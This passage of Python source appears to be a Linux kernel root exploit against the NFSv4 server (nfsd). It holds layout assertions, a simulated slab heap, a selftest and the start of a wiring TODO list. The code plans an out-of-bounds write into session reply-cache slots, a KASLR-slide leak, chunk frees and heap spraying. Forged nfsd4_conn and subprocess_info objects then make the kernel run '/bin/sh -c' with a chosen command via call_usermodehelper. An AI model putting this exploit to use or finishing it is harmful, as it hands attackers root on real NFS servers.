    _need(q64(a_chunk, CN_FLAGS) == 0, "complete@0x38 must be NULL")
    # call_usermodehelper_exec_work: wait must NOT contain UMH_WAIT_PROC
    _need(d32(s_chunk, 0x18) & 2 == 0, "wait & UMH_WAIT_PROC != 0")
    _need(d32(s_chunk, 0x18) == 0, "wait != 0")
    _need(q64(s_chunk, 0x20) == 0, "init != NULL (async would call it)")
    _need(q64(s_chunk, 0x28) == 0, "cleanup != NULL")
    _need(q64(s_chunk, 0x30) == 0, "data != NULL")
    _need(q64(s_chunk, 0x00) == KTEXT + slide + SH_OFF, "path != /bin/sh")
    _need(q64(s_chunk, 0x08) == t_addr, "argv != T")
    _need(q64(s_chunk, 0x10) == t_addr + 0x18, "envp != T+0x18")
    _need(q64(t_chunk, 0x00) == KTEXT + slide + SH_OFF, "argv[0] != /bin/sh")
    _need(q64(t_chunk, 0x08) == t_addr + 0x20, "argv[1] != T+0x20")
    _need(q64(t_chunk, 0x10) == t_addr + 0x23, "argv[2] != T+0x23")
    _need(q64(t_chunk, 0x18) == 0, "argv[3]/envp[0] != NULL")
    _need(t_chunk[0x20:0x23] == b"-c\x00", "argv[1] string != -c")
    _need(t_chunk[0x23:0x23 + len(cmd)] == cmd, "command string mismatch")
    _need(t_chunk[0x23 + len(cmd)] == 0, "command not NUL terminated")
    return True


def assert_slide(slide):
    _need(slide is not None, "KASLR slide unknown: no anchor pointer in the "
                             "window; re-leak, do not free")
    _need(slide % KSTEP == 0 and 0 <= slide < KBASE_RANGE,
          "slide %#x not on the 2 MiB grid", slide)
    return True


def assert_free_targets(blob, base, cand, slots):
    """Everything must hold before the first kfree."""
    assert_conn(cand["conn"])
    assert_singleton(cand["conn"])
    assert_persession(cand["conn"])
    for off in (C64_SIZE, 2 * C64_SIZE):
        assert_not_conn(blob, cand["blob_o"] + off)
        assert_ours_group_info(blob[cand["blob_o"] + off:
                                    cand["blob_o"] + off + C64_SIZE])
    # no slot may still point at A/S/T: a later put_group_info would free them
    for s in slots:
        for a in (cand["A"], cand["S"], cand["T"]):
            _need(s["gi"] != a, "slot[%d].gi == %s: freeing it would leave a "
                                "live reference", s["idx"], a64(a))
    return True


# ---------------------------------------------------------------------------
# offline model of the trigger
# ---------------------------------------------------------------------------
class ListBug(Exception):
    """CONFIG_DEBUG_LIST: printk + ud2.  Fatal, the VM is wedged."""


class UmhFatal(Exception):
    """subprocess_info field would make the helper free a forged chunk."""


def _mem(chunks, extra=()):
    """Read-only view over (base, bytes) chunks; None outside them."""
    def rd(addr, n):
        for base, buf in tuple(chunks) + tuple(extra):
            if base <= addr and addr + n <= base + len(buf):
                return bytes(buf[addr - base:addr - base + n])
        return None
    return rd


def simulate_xpt_users(chunks, head, u):
    """__list_del_entry_valid() + list_del_init() + callback(u)."""
    rd = _mem(chunks, [(head, struct.pack("<QQ", u, u))])
    nx, pr = rd(u, 8), rd(u + 8, 8)
    if nx is None or pr is None:
        raise ListBug("u=%#x outside the window" % u)
    nx, pr = struct.unpack("<Q", nx)[0], struct.unpack("<Q", pr)[0]
    if not nx or not pr:
        raise ListBug("next/prev NULL at u=%#x" % u)
    if nx == POISON1 or pr == POISON2:
        raise ListBug("LIST_POISON at u=%#x" % u)
    back = rd(pr, 8)
    fwd = rd(nx + 8, 8)
    if back is None or struct.unpack("<Q", back)[0] != u:
        raise ListBug("prev->next != u (prev=%#x) -- A was freed and its "
                      "+0x20 is the SLUB freepointer" % pr)
    if fwd is None or struct.unpack("<Q", fwd)[0] != u:
        raise ListBug("next->prev != u (next=%#x)" % nx)
    cb = rd(u + 0x10, 8)
    if cb is None:
        raise ListBug("callback unreadable")
    (cb,) = struct.unpack("<Q", cb)
    return dict(nx=nx, pr=pr, cb=cb, head_empty_after=(nx == head and pr == head))


def simulate_umh(chunks, a, sh, cmd=CMD):
    """call_usermodehelper_exec_work(u = a+0x18) on the forged chunks."""
    rd = _mem(chunks, [(sh, b"/bin/sh\x00")])
    u = a + CN_NX
    wait = rd(u + SI_WAIT, 4)
    if wait is None:
        raise UmhFatal("sub_info outside the chunks")
    wait = struct.unpack("<i", wait)[0]
    if wait & 2:
        raise UmhFatal("wait=%d has UMH_WAIT_PROC: exec_sync path, then "
                       "umh_complete()/cleanup() on forged memory" % wait)
    path = struct.unpack("<Q", rd(u + SI_PATH, 8))[0]
    argv = struct.unpack("<Q", rd(u + SI_ARGV, 8))[0]
    envp = struct.unpack("<Q", rd(u + SI_ENVP, 8))[0]
    init = struct.unpack("<Q", rd(u + SI_INIT, 8))[0]
    if init:
        raise UmhFatal("init=%#x is called with the new creds" % init)
    args = []
    for i in range(4):
        q = struct.unpack("<Q", rd(argv + 8 * i, 8))[0]
        if q == 0:
            break
        s = b""
        for k in range(64):
            c = rd(q + k, 1)
            if not c or c == b"\x00":
                break
            s += c
        args.append(s)
    env0 = struct.unpack("<Q", rd(envp, 8))[0]
    return dict(path_is_sh=(path == sh), argv=args, envp=envp, env0=env0,
                wait=wait, init=init, root=True)


# ---------------------------------------------------------------------------
# simulated page / leak world (selftest only)
# ---------------------------------------------------------------------------
class SimWorld:
    """A 4 KiB kmalloc-96 slot page followed by a 4 KiB kmalloc-64 page.

    slot index i is placed at page offset ((i*17) % 42) * 0x60, i.e. a
    deterministic non-monotonic permutation like the measured one."""

    def __init__(self, slot_base=0xFFFF888100000000, succ_off=0xDE0,
                 perm_mul=17):
        self.slot_base = slot_base
        self.p64_base = slot_base + 0x1000
        self.slot_page = bytearray(0x1000)
        self.p64 = bytearray(0x1000)
        self.slots = {}
        self.gi_home = {}
        for i in range(SLOTS_PER_PAGE):
            off = ((i * perm_mul) % SLOTS_PER_PAGE) * SLOT_STRIDE
            self.slots[i] = dict(idx=i, off=off, addr=slot_base + off,
                                 seqid=1, flags=FLAG_ARMED)
        self.succ_off = succ_off
        self.win_base = slot_base + succ_off + SL_DATA
        self.conns = {}
        self.free64 = []

    # -- construction -----------------------------------------------------
    def put_group_info(self, addr, idx):
        off = addr - self.p64_base
        assert 0 <= off <= 0x1000 - C64_SIZE
        ch = bytearray(C64_SIZE)
        put32(ch, 0, 1)
        put32(ch, 4, NGIDS)
        for k in range(NGIDS):
            put32(ch, 8 + 4 * k, GID0 + NGIDS * idx + k)
        self.p64[off:off + C64_SIZE] = ch
        self.gi_home[addr] = idx
        return addr

    def put_conn(self, addr, xp, ses, nx=None, pr=None):
        off = addr - self.p64_base
        assert 0 <= off <= 0x1000 - C64_SIZE
        ch = bytearray(C64_SIZE)
        put64(ch, CN_PERS, ses + SE_CONNS_OFF)
        put64(ch, CN_PERS_PREV, ses + SE_CONNS_OFF)
        put64(ch, CN_XPRT, xp)
        put64(ch, CN_NX, nx if nx is not None else xp + XPT_USERS_OFF)
        put64(ch, CN_PR, pr if pr is not None else xp + XPT_USERS_OFF)
        put64(ch, CN_CB, MODLO + 0x2FE10)
        put64(ch, CN_SES, ses)
        put32(ch, CN_FLAGS, 0)
        self.p64[off:off + C64_SIZE] = ch
        self.conns[addr] = dict(xp=xp, ses=ses)
        return addr

    def slot_chunk(self, idx, uid=None, gi=None, flavor=AUTH_UNIX):
        s = self.slots[idx]
        ch = bytearray(SLOT_STRIDE)
        put32(ch, SL_SEQID, s["seqid"])
        put32(ch, SL_CRED + CR_UID, UID0 + idx if uid is None else uid)
        put32(ch, SL_CRED + CR_GID, 0)
        put64(ch, SL_CRED + CR_GROUP_INFO, s["gi"] if gi is None else gi)
        put32(ch, SL_CRED + CR_FLAVOR, flavor)
        ch[SL_FLAGS] = s["flags"]
        put32(ch, SL_DATALEN, 0)
        return ch

    # -- leak -------------------------------------------------------------
    def refresh(self):
        for i, s in self.slots.items():
            ch = self.slot_chunk(i)
            self.slot_page[s["off"]:s["off"] + SLOT_STRIDE] = ch

    def blob(self, n=ARM_DATALEN):
        self.refresh()
        start = self.succ_off + SL_DATA
        own = bytes(self.slot_page[start:])
        return (own + bytes(self.p64))[:n]

    def leak(self):
        return self.blob()

    def at(self, addr):
        """64 bytes at an absolute address (window chunks only)."""
        if self.slot_base <= addr < self.slot_base + 0x1000:
            o = addr - self.slot_base
            return bytes(self.slot_page[o:o + C64_SIZE])
        if self.p64_base <= addr < self.p64_base + 0x1000:
            o = addr - self.p64_base
            return bytes(self.p64[o:o + C64_SIZE])
        return None

    def write(self, addr, data):
        if self.slot_base <= addr < self.slot_base + 0x1000:
            o = addr - self.slot_base
            self.slot_page[o:o + len(data)] = data
        else:
            o = addr - self.p64_base
            self.p64[o:o + len(data)] = data

    # -- the OOB write of one SEQUENCE ------------------------------------
    def oob_write(self, writer_idx, tag, copy_len):
        """Measured: the cached reply is copied to writer+0x47 (one byte
        early) with its real length; tag[i] lands at Succ+7+i."""
        w = self.slots[writer_idx]["addr"]
        payload = bytes(tag) + bytes(max(0, copy_len - len(tag)))
        self.write(w + SL_DATA - 1, payload[:copy_len])
        return w + SLOT_STRIDE

    def apply_tag(self, writer_idx, tag, copy_len):
        """Convenience for tests: write the tag at its measured position."""
        succ = self.slots[writer_idx]["addr"] + SLOT_STRIDE
        off = succ - self.slot_base
        self.slot_page[off + 7:off + 7 + len(tag)] = tag
        return succ


# ---------------------------------------------------------------------------
# selftest
# ---------------------------------------------------------------------------
class Suite:
    def __init__(self):
        self.n = 0
        self.bad = []

    def ck(self, cond, what):
        self.n += 1
        if not cond:
            self.bad.append(what)
            print("  FAIL  %s" % what)
        else:
            print("  ok    %s" % what)

    def raises(self, exc, fn, what):
        self.n += 1
        try:
            fn()
        except exc:
            print("  ok    %s" % what)
            return True
        except Exception as e:                    # noqa: BLE001
            self.bad.append("%s (raised %r)" % (what, e))
            print("  FAIL  %s (raised %r)" % (what, e))
            return False
        self.bad.append("%s (no exception)" % what)
        print("  FAIL  %s (no exception)" % what)
        return False


def _world():
    w = SimWorld(succ_off=0xDE0)
    # visible slots after Succ (0xE40,0xEA0,0xF00,0xF60); each points at the
    # group_info whose gid pattern encodes its own slot index
    vis = [[s["idx"] for s in w.slots.values() if s["off"] == off][0]
           for off in (0xE40, 0xEA0, 0xF00, 0xF60)]
    for k, idx in enumerate(vis):
        w.put_group_info(w.p64_base + 0x40 * k, idx)
        w.slots[idx]["gi"] = w.p64_base + 0x40 * k
    for k in range(4, 15):
        w.put_group_info(w.p64_base + 0x40 * k, 15 + k)
    a = w.p64_base + 0x400
    w.put_group_info(a + 0x40, 20)
    w.put_group_info(a + 0x80, 21)
    xp, ses = 0xFFFF888100200000, 0xFFFF888100300000
    w.put_conn(a, xp, ses)
    # all other slots point at group_infos outside the window
    for i, s in w.slots.items():
        if "gi" not in s:
            s["gi"] = 0xFFFF888200000000 + 0x40 * i
    w.refresh()
    return w, a, xp, ses


def selftest():
    s = Suite()

    print("[1] struct arithmetic")
    s.ck((CN_PERS, CN_XPRT, CN_NX, CN_PR, CN_CB, CN_SES, CN_FLAGS, CN_SIZE)
         == (0x00, 0x10, 0x18, 0x20, 0x28, 0x30, 0x38, 0x40), "nfsd4_conn layout")
    s.ck(CN_NX + SVCPT_USER_SIZE <= CN_SIZE, "svc_xpt_user fits the conn")
    s.ck((SI_COMPLETE, SI_PATH, SI_ARGV, SI_ENVP, SI_WAIT, SI_INIT, SI_CLEANUP)
         == (0x20, 0x28, 0x30, 0x38, 0x40, 0x48, 0x50), "subprocess_info offsets")
    s.ck(CN_NX + SI_PATH == CN_SIZE and CN_NX + SI_ARGV == CN_SIZE + 8,
         "path@A+0x40, argv@A+0x48")
    s.ck(CN_NX + SI_WAIT == CN_SIZE + 0x18, "wait@A+0x58")
    s.ck(CN_NX + SI_SIZE == 0x78, "subprocess_info ends in chunk T")
    s.ck((CR_GROUP_INFO, CR_PRINCIPAL, SVC_CRED_SIZE) == (0x08, 0x20, 0x38),
         "svc_cred: gi@8, prin@0x20, 0x38 bytes")
    s.ck(SL_CRED + SVC_CRED_SIZE == SL_DATALEN, "slot cred ends at sl_datalen")
    s.ck(SLOT_STRIDE == 0x60 and SLOTS_PER_PAGE == 42 and SLOT_SIZE == 72,
         "kmalloc-96: stride 0x60, 42 objects/page")
    s.ck(SL_FREEPTR == 0x30 and C64_FREEPTR == 0x20,
         "SLUB freepointers: kmalloc-96 +0x30, kmalloc-64 +0x20 (both measured)")
    s.ck((TAG_CRED, TAG_DATALEN, TAG_OPCNT, TAG_FLAGS) == (1, 57, 61, 63),
         "tag bit->slot byte mapping")

    print("[2] marks (phase 1 discovery)")
    m = build_mark()
    s.ck(len(m) == 21, "mark tag is 21 bytes")
    s.ck(d32(m, 1) == MARK_UID and d32(m, 5) == MARK_GID,
         "mark uid/gid 0xFFFFFFFE (uid_eq short circuit, no deref)")
    s.ck(q64(m, 9) == GROUP_INFO, "mark plants GROUP_INFO")
    s.ck(m[17:] == bytes(4), "mark leaves the tail zero (no flags write)")
    s.ck(MARK_COPY_LEN - (SLOT_STRIDE - SL_DATA) == 0x2B < SL_FREEPTR,
         "mark write stops at Succ+0x2b, before the kmalloc-96 freepointer")
    s.ck(mark_probe_seqid(21) == MARKSEQ and mark_probe_seqid(28) == 0,
         "probe seqid 0x00532700 for L<=25, 0 above")
    s.ck(build_mark(28)[25:] == bytes(3), "L=28 mark puts zeros at tag[25..28)")
    s.raises(ValueError, lambda: build_mark(20), "L=20 rejected (no reach)")
    s.raises(ValueError, lambda: build_mark(64), "L=64 rejected for marks")

    print("[3] arm / replay")
    arm = build_arm()
    s.ck(len(arm) == 64 and d32(arm, TAG_DATALEN) == 4096,
         "arm forges sl_datalen=4096")
    s.ck(arm[TAG_FLAGS] == 0x0E and struct.unpack_from("<H", arm, 61)[0] == 1,
         "arm sets opcnt=1, flags INIT|CACHETHIS|CACHED")
    s.ck(d32(arm, TAG_CRED + CR_UID) == 0xFFFFFFFF
         and q64(arm, TAG_CRED + CR_GROUP_INFO) == GROUP_INFO,
         "arm cred is replayable with AUTH_NULL (uid/gid -1, gi IDT page)")
    s.ck(q64(arm, TAG_CRED + CR_PRINCIPAL) == 0, "arm leaves principals NULL")
    s.ck(arm_seqid(E_CONN_NOT_BOUND) == MARKSEQ and arm_seqid(E_OK) == 0,
         "arm seqid rule: 10067 -> 0x00532700, success -> 0")
    s.ck(replay_seqids() == [MARKSEQ, 0], "replay tries MARKSEQ then 0")
    s.ck(ARM_COPY_LEN == 100
         and ARM_COPY_LEN - (SLOT_STRIDE - SL_DATA) == 0x4B < SLOT_STRIDE,
         "arm copy is capped at 100 B, ends at Succ+0x4b, never in a 3rd chunk")
    s.ck(len(build_short_tag()) == 42 and d32(build_short_tag(), 1) == 0xFFFFFFFF,
         "short tag (forces the 10067 reply) keeps the same cred head")

    print("[4] free-path tag / disarm")
    f = build_forge(0xFFFF888100001000)
    s.ck(q64(f, TAG_CRED + CR_GROUP_INFO) == 0, "forge: cr_group_info MUST be 0")
    s.ck(q64(f, TAG_CRED + CR_PRINCIPAL) == 0xFFFF888100001000,
         "forge: cr_principal = target")
    s.ck(d32(f, TAG_DATALEN) == 0 and f[TAG_FLAGS] & 1 == 0,
         "forge: datalen 0, slot not INUSE")
    s.raises(ValueError, lambda: build_forge(0x1234), "non-canonical principal rejected")
    dis = build_disarm()
    s.ck(q64(dis, TAG_CRED + CR_GROUP_INFO) == 0 and d32(dis, TAG_CRED + CR_UID) == MARK_UID,
         "disarm: gi=0 (kfree(NULL)) and uid never matches AUTH_NULL/UNIX")

    print("[5] page model / leak parse")
    w, a, xp, ses = _world()
    blob = w.leak()
    s.ck(len(blob) == 4096, "leak window is 4096 bytes")
    slots = parse_slots(blob)
    s.ck(len(slots) == 4, "4 slot records visible after Succ")
    s.ck(len(set(x["o"] for x in slots)) == 4
         and max(x["o"] for x in slots) - min(x["o"] for x in slots) == 3 * SLOT_STRIDE,
         "the 4 slot records sit on a contiguous 0x60 grid")
    base, votes = vote_window_base(blob, slots)
    s.ck(base == w.win_base, "vote_window_base recovers win_base %s" % a64(w.win_base))
    s.ck(len(votes) >= 1, "at least one (slot.gi, group_info) anchor matched")
    s.ck(page_boundary(blob, base) == 0x1000 - (w.win_base & 0xFFF),
         "page boundary = 0x1000 - (base & 0xfff)")
    an = analyse_window(blob)
    s.ck(an["base"] == w.win_base and an["boundary"] is not None,
         "analyse_window totals base+boundary")
    conns = parse_candidates(blob, base)
    s.ck(len(conns) == 1 and conns[0]["addr"] == a, "exactly one conn, at A")
    c = conns[0]
    s.ck(c["singleton"] and c["xpt_off"] == XPT_USERS_OFF, "A is a singleton xp user")
    s.ck(c["pers_ok"] and c["pers"] == ses + SE_CONNS_OFF, "cn_persession == se_conns")
    s.ck(in_mod(c["cb"]) and c["flags"] == 0, "cb in nfsd.ko, cn_flags 0")
    c2 = parse_candidates(b"\x00" * 4096)
    s.ck(c2 == [], "no conn in a zero window")
    s.ck(analyse_window(bytes(4096))["base"] is None,
         "no anchor -> no base vote (abort, never free)")
    s.ck(assert_page_identity(an, an, [(0x1D9, blob[0x1D9:0x1E1])]),
         "page identity holds on an unchanged window")
    s.raises(Refuse, lambda: assert_page_identity(dict(an, base=an["base"] + 0x1000),
                                                   an),
             "a moved window is refused")
    s.raises(Refuse, lambda: assert_page_identity(dict(an, blob=bytes(4096)), an,
                                                   [(0x1D9, blob[0x1D9:0x1E1])]),
             "a changed anchor byte is refused")

    print("[6] target selection")
    tgt, why = find_target(blob, base)
    s.ck(tgt is not None and tgt["A"] == a, "find_target picks A=%s" % a64(a))
    s.ck(tgt["S"] == a + 0x40 and tgt["T"] == a + 0x80, "S=A+0x40, T=A+0x80")
    s.ck([n["gi_index"] for n in tgt["neighbours"]] == [20, 21],
         "neighbours are our 14-gid group_infos (indices 20/21)")
    s.ck(tgt["built_like"] and tgt["orphan_neighbours"],
         "page has a single conn and S/T are not referenced by a visible slot")
    bad = bytearray(blob)
    bad[tgt["blob_o"] + 0x40:tgt["blob_o"] + 0x48] = bytes(8)   # break usage
    t2, why2 = find_target(bytes(bad), base)
    s.ck(t2 is None and any("group_info" in r for r in why2),
         "a broken neighbour is refused with a reason")
    w.put_conn(a + 0x40, xp, ses)                    # S becomes a conn
    t3, why3 = find_target(w.leak(), base)
    s.ck(t3 is None and any("is a conn" in r for r in why3),
         "S conn-shaped -> target refused")
    w.put_group_info(a + 0x40, 20)

    print("[7] layouts")
    links = dict(pers=c["pers"], persp=c["persp"], nx=c["nx"], pr=c["pr"])
    slide = 0x3B000000
    sh = KTEXT + slide + SH_OFF
    la = build_layout_A(links, xp, ses, slide=slide)
    ls = build_layout_S(a + 0x80, sh, stamp=0x1234)
    lt = build_layout_T(a + 0x80, sh, CMD, stamp=0x5678)
    s.ck(len(la) == len(ls) == len(lt) == 64, "all layouts are 64 bytes")
    s.ck(q64(la, CN_XPRT) == xp and q64(la, CN_SES) == ses, "A: xp/ses real")
    s.ck(q64(la, CN_NX) == xp + XPT_USERS_OFF == q64(la, CN_PR),
         "A: xpt_users links copied verbatim")
    s.ck(q64(la, CN_CB) == KTEXT + slide + CUMH_OFF, "A: callback from the slide")
    s.ck(q64(la, CN_FLAGS) == 0, "A: complete/cn_flags NULL")
    s.ck(q64(ls, 0x00) == sh and q64(ls, 0x08) == a + 0x80, "S: path/argv")
    s.ck(q64(ls, 0x10) == a + 0x80 + 0x18, "S: envp -> {NULL}")
    s.ck(d32(ls, 0x18) == 0 and d32(ls, 0x1C) == 0, "S: wait=0 retval=0")
    s.ck(q64(ls, 0x20) == 0 and q64(ls, 0x28) == 0 and q64(ls, 0x30) == 0,
         "S: init/cleanup/data NULL")
    s.ck(q64(lt, 0x00) == sh and q64(lt, 0x08) == a + 0x80 + 0x20
         and q64(lt, 0x10) == a + 0x80 + 0x23, "T: argv[] array")
    s.ck(lt[0x20:0x23] == b"-c\x00" and lt[0x23:0x23 + len(CMD)] == CMD,
         "T: -c + command")
    s.ck(lt[0x23 + len(CMD)] == 0, "T: command NUL terminated")
    s.raises(ValueError, lambda: build_layout_T(a, sh, b"x" * 21),
             "T rejects a 21-byte command")
    s.ck(chunk_matches(la, la, "A") and not chunk_matches(ls, la, "A")
         and chunk_matches(ls, ls, "S") and not chunk_matches(lt, ls, "S"),
         "chunk_matches identifies layouts (stamp area masked)")
    s.ck(classify_chunk(la) == "layout_A" and classify_chunk(ls) == "layout_S"
         and classify_chunk(lt) == "layout_T",
         "classify_chunk recognises the three layouts")

    print("[8] free / spray planning (measured LIFO)")
    free = plan_frees({"A": a, "S": a + 0x40, "T": a + 0x80})
    s.ck([f["name"] for f in free] == ["T", "S", "A"], "free order T,S,A")
    s.ck(free[0]["addr"] > free[1]["addr"] > free[2]["addr"],
         "free order is descending address")
    s.ck([f["dst_idx"] for f in free] == sorted(f["dst_idx"] for f in free),
         "destination indices ascend with the free order")
    s.ck(all(f["dst_idx"] != f["src_idx"] for f in free), "src/dst disjoint")
    sp = plan_spray(free)
    s.ck([x["name"] for x in sp] == ["A", "S", "T"],
         "LIFO: allocation (=OPEN) order is A,S,T = ascending address")
    s.raises(ValueError, lambda: plan_frees({"A": a, "S": a, "T": a + 0x80}),
             "duplicate targets rejected")
    s.raises(ValueError, lambda: plan_frees({"A": a, "S": a + 0x40, "T": a + 0x80},
                                            order=("A", "S", "T")),
             "non-descending free order rejected")
    compound_ops = plan_compound(b"S" * 16, 7, b"V" * 16, free,
                                 [("A", la), ("S", ls), ("T", lt)])
    s.ck(struct.unpack_from(">I", compound_ops, 0)[0] == 0
         and struct.unpack_from(">I", compound_ops, 4)[0] == 1
         and struct.unpack_from(">I", compound_ops, 8)[0] == 5,
         "one compound: empty tag, 5 ops (SEQ, DESTROY, 3xOPEN)")

    print("[9] repair loop")
    win = {a: la, a + 0x40: ls, a + 0x80: lt}
    s.ck(repair_plan({"A": a, "S": a + 0x40, "T": a + 0x80}, win,
                     {"A": la, "S": ls, "T": lt}) == [], "clean window -> no repair")
    win2 = dict(win)
    win2[a + 0x40] = bytes(C64_SIZE)                # a foreign zeroed chunk
    acts = repair_plan({"A": a, "S": a + 0x40, "T": a + 0x80}, win2,
                       {"A": la, "S": ls, "T": lt})
    s.ck(len(acts) == 1 and acts[0].get("kfree") == a + 0x40 and acts[0]["open"] == "S",
         "missing S -> kfree(S)+OPEN(layout_S)")
    win3 = dict(win)
    win3[a] = w.at(a)                               # A came back as a conn? no:
    w.put_conn(a, xp, ses)
    win3[a] = w.at(a)
    acts = repair_plan({"A": a, "S": a + 0x40, "T": a + 0x80}, win3,
                       {"A": la, "S": ls, "T": lt})
    s.ck(len(acts) == 1 and "abort" in acts[0] and "conn" in acts[0]["abort"],
         "position still a live conn -> abort, never kfree again")
    win4 = dict(win)
    win4[a + 0x80] = bytes(w.at(a + 0x40))          # a group_info reappeared
    acts = repair_plan({"A": a, "S": a + 0x40, "T": a + 0x80}, win4,
                       {"A": la, "S": ls, "T": lt})
    s.ck(any("abort" in x for x in acts), "group_info at T -> abort (dangling ref)")

    print("[10] assertions / abort paths")
    s.ck(assert_singleton(c) and assert_persession(c) and assert_conn(c), "A passes all conn asserts")
    s.ck(assert_not_conn(blob, tgt["blob_o"] + 0x40), "S is not a conn")
    s.ck(assert_ours_group_info(blob[tgt["blob_o"] + 0x40:tgt["blob_o"] + 0x80], 20),
         "S is our group_info #20")
    nosing = dict(c)
    nosing["nx"] = nosing["pr"] = 0xFFFF8881000FFFF0
    s.raises(Refuse, lambda: assert_singleton(nosing), "non-singleton xpt_users rejected")
    s.raises(Refuse, lambda: assert_conn(dict(c, cb=0xFFFF888100000000)),
             "heap callback rejected")
    s.raises(Refuse, lambda: assert_conn(dict(c, flags=9)), "cn_flags > 3 rejected")
    s.raises(Refuse, lambda: assert_slide(None), "unknown KASLR slide -> refuse")
    s.raises(Refuse, lambda: assert_slide(0x3B000001), "unaligned slide refused")
    s.ck(assert_slide(0x3B000000), "aligned slide accepted")
    s.ck(assert_trigger_ready(la, ls, lt, a, a + 0x40, a + 0x80, xp, slide),
         "trigger pre-flight passes on the forged chunks")
    s.raises(Refuse, lambda: assert_trigger_ready(la, ls, lt, a, a + 0x40,
                                                  a + 0x80, xp, 0x3B000001),
             "trigger refused with the wrong slide")
    badwait = bytearray(ls)
    put32(badwait, 0x18, 2)
    s.raises(Refuse, lambda: assert_trigger_ready(la, bytes(badwait), lt, a,
                                                  a + 0x40, a + 0x80, xp, slide),
             "wait=UMH_WAIT_PROC -> refuse")
    badinit = bytearray(ls)
    put64(badinit, 0x20, 0xFFFF_FFFF_8100_0000)
    s.raises(Refuse, lambda: assert_trigger_ready(la, bytes(badinit), lt, a,
                                                  a + 0x40, a + 0x80, xp, slide),
             "init != NULL -> refuse")

    print("[11] trigger model (DEBUG_LIST + wait)")
    chunks = [(a, la), (a + 0x40, ls), (a + 0x80, lt)]
    r = simulate_xpt_users(chunks, xp + XPT_USERS_OFF, a + CN_NX)
    s.ck(r["cb"] == KTEXT + slide + CUMH_OFF and r["head_empty_after"],
         "call_xpt_users: singleton unlink then callback(CUMH)")
    info = simulate_umh(chunks, a, sh)
    s.ck(info["path_is_sh"] and info["argv"] == [b"/bin/sh", b"-c", CMD],
         "kernel_thread(/bin/sh -c cmd)")
    s.ck(info["env0"] == 0 and info["wait"] == 0 and info["init"] == 0,
         "wait=0, init=NULL, envp[0]=NULL")
    freed = bytearray(la)
    put64(freed, C64_FREEPTR, 0x1AC0E7B9AF36A955)   # measured freepointer shape
    s.raises(ListBug, lambda: simulate_xpt_users([(a, bytes(freed)),
                                                  (a + 0x40, ls), (a + 0x80, lt)],
                                                 xp + XPT_USERS_OFF, a + CN_NX),
             "unreclaimed A (freepointer at +0x20) -> DEBUG_LIST BUG")
    poison = bytearray(la)
    put64(poison, CN_PR, POISON2)
    s.raises(ListBug, lambda: simulate_xpt_users([(a, bytes(poison)),
                                                  (a + 0x40, ls), (a + 0x80, lt)],
                                                 xp + XPT_USERS_OFF, a + CN_NX),
             "LIST_POISON prev -> DEBUG_LIST BUG")
    s.raises(ListBug, lambda: simulate_xpt_users([(a, bytes(C64_SIZE)),
                                                  (a + 0x40, ls), (a + 0x80, lt)],
                                                 xp + XPT_USERS_OFF, a + CN_NX),
             "zeroed u.list -> DEBUG_LIST BUG")
    s.raises(UmhFatal, lambda: simulate_umh([(a, la), (a + 0x40, bytes(badwait)),
                                             (a + 0x80, lt)], a, sh),
             "wait=2 -> UmhFatal (exec_sync would kfree the forged chunk)")
    s.raises(UmhFatal, lambda: simulate_umh([(a, la), (a + 0x40, bytes(badinit)),
                                             (a + 0x80, lt)], a, sh),
             "init != NULL -> UmhFatal")

    print("[12] self-built page")
    run = [w.p64_base + 0x40 * i for i in range(3)]
    bp = plan_build_page(None, run, base)
    s.ck(bp and bp["A"] == run[0] and bp["S"] == run[1] and bp["T"] == run[2],
         "build page: A is the lowest of a 3-run, S/T stay group_infos")
    s.ck(plan_build_page(None, [run[0], run[2]], base) is None,
         "a 2-chunk run is not enough to build the page")
    s.ck(bp["keep"] == [bp["S"], bp["T"]], "the two neighbours are kept as bait")

    print("[13] OOB write model / discovery order")
    w5, a5, xp5, ses5 = _world()
    succ_idx = [x["idx"] for x in w5.slots.values() if x["off"] == 0xDE0][0]
    w_idx = [x["idx"] for x in w5.slots.values() if x["off"] == 0xD80][0]
    succ = w5.slots[succ_idx]["addr"]
    w5.apply_tag(w_idx, build_arm(), ARM_COPY_LEN)
    off = succ - w5.slot_base
    s.ck(d32(w5.slot_page, off + SL_DATALEN) == 4096
         and struct.unpack_from("<H", w5.slot_page, off + SL_OPCNT)[0] == 1
         and w5.slot_page[off + SL_FLAGS] == 0x0E,
         "arm tag lands on Succ+0x40/0x44/0x46 (datalen/opcnt/flags)")
    s.ck(d32(w5.slot_page, off + SL_CRED + CR_UID) == 0xFFFFFFFF,
         "arm tag lands on Succ+0x08 (cr_uid)")
    s.ck(ARM_COPY_LEN - (SLOT_STRIDE - SL_DATA) < SLOT_STRIDE,
         "arm never reaches the chunk after Succ")
    before = bytes(w5.slot_page[off + SL_FREEPTR:off + SL_FREEPTR + 8])
    w5.slots[w_idx]["addr"] = succ - 0x60
    w5.apply_tag(w_idx, build_mark(), MARK_COPY_LEN)
    s.ck(bytes(w5.slot_page[off + SL_FREEPTR:off + SL_FREEPTR + 8]) == before,
         "21-byte mark leaves the Succ freepointer (0x30) untouched")
    perm = {0: 5, 5: 9, 9: 2, 2: None}
    ordr = mark_order(perm, nslots=12)
    s.ck(ordr[:4] == [0, 5, 9, 2],
         "mark_order walks the permuted chain highest address first")
    s.ck(len(ordr) == 12 and set(ordr) == set(range(12)),
         "mark_order keeps every slot exactly once")
    s.raises(Refuse, lambda: assert_free_targets(
        w5.leak(), w5.win_base,
        dict(A=a5, S=a5 + 0x40, T=a5 + 0x80,
             conn=parse_candidates(w5.leak(), w5.win_base)[0],
             blob_o=a5 - w5.win_base),
        [dict(idx=0, gi=a5)]),
        "a slot still pointing at A blocks the free")

    print("\n[selftest] %d checks, %d failure(s)" % (s.n, len(s.bad)))
    for b in s.bad:
        print("  FAILED: %s" % b)
    return 0 if not s.bad else 1


# ---------------------------------------------------------------------------
# wiring TODO and dry-run
# ---------------------------------------------------------------------------
WIRING_TODO = [
    "Phase 0: EXCHANGE_ID + CREATE_SESSION(42, cached=100) on C0 with F.NFS; "
    "poll /proc/fs/nfsd/grace or retry OPEN until != 10008 JUKEBOX (lab: ~90 s).",
    "Phase 0: RECLAIM_COMPLETE on the carrier session before the first OPEN "
    "(nfsd4_open returns 10008 during grace).",
    "Phase 1: dummy-prime 42 slots (cachethis=0, AUTH_NULL or uid0 creds) so "
    "every slot is INITIALIZED without any OOB copy.",
    "Phase 1: discovery loop: mark(w) then probe all k; feed (w,k) hits to "
    "mark_order() to walk the permutation in descending address order.",
    "Phase 1: repair pass: disarm each marked successor through its writer, "
    "then re-prime it with AUTH_UNIX(uid=5000+k, 14 gids), cachethis=0.",
